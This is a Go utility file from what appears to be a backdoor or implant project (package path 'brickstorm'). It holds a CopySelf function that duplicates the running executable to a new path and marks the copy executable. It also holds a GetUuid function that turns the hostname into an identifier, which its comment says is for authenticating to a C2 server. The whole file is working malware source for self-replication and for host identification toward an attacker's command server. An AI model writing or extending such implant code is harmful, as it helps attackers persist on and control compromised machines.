package util

import (
	"crypto/md5"
	"encoding/hex"
	"brickstorm/logger"
	"io"
	"os"
)

/*
copySelf

	About:
		Copies the currently running process to the file path provided
	Parameters:
		COPY_FILE_PATH: the desired file path to copy to
	Returns:
		Error
*/
func CopySelf(COPY_FILE_PATH string) error {
	srcPath, err := os.Executable()
	if err != nil {
		logger.Error("Could not get current process path. Aborting.")
		return err
	}

	srcFile, err := os.Open(srcPath)
	if err != nil {
		logger.Error("Could not open source file. Aborting")
		return err
	}
	defer srcFile.Close()

	dstFile, err := os.Create(COPY_FILE_PATH)
	if err != nil {
		logger.Error("Could not create new file. Aborting")
		return err
	}
	defer dstFile.Close()

	_, err = io.Copy(dstFile, srcFile)
	if err != nil {
		logger.Error("Could not copy file bytes. Aborting")
		return err
	}

	err = os.Chmod(COPY_FILE_PATH, 0755)
	if err != nil {
		logger.Error("Could not set file permissions. Aborting")
		return err
	}

	return nil
}

/*
GetUuid

	About:
		Generates an unique identifier for the running process for authentication to C2 server.
	Returns:
		UUID string
*/
func GetUuid() string {
	hostName, _ := os.Hostname()
	hash := md5.Sum([]byte(hostName))
	return hex.EncodeToString(hash[:])
}
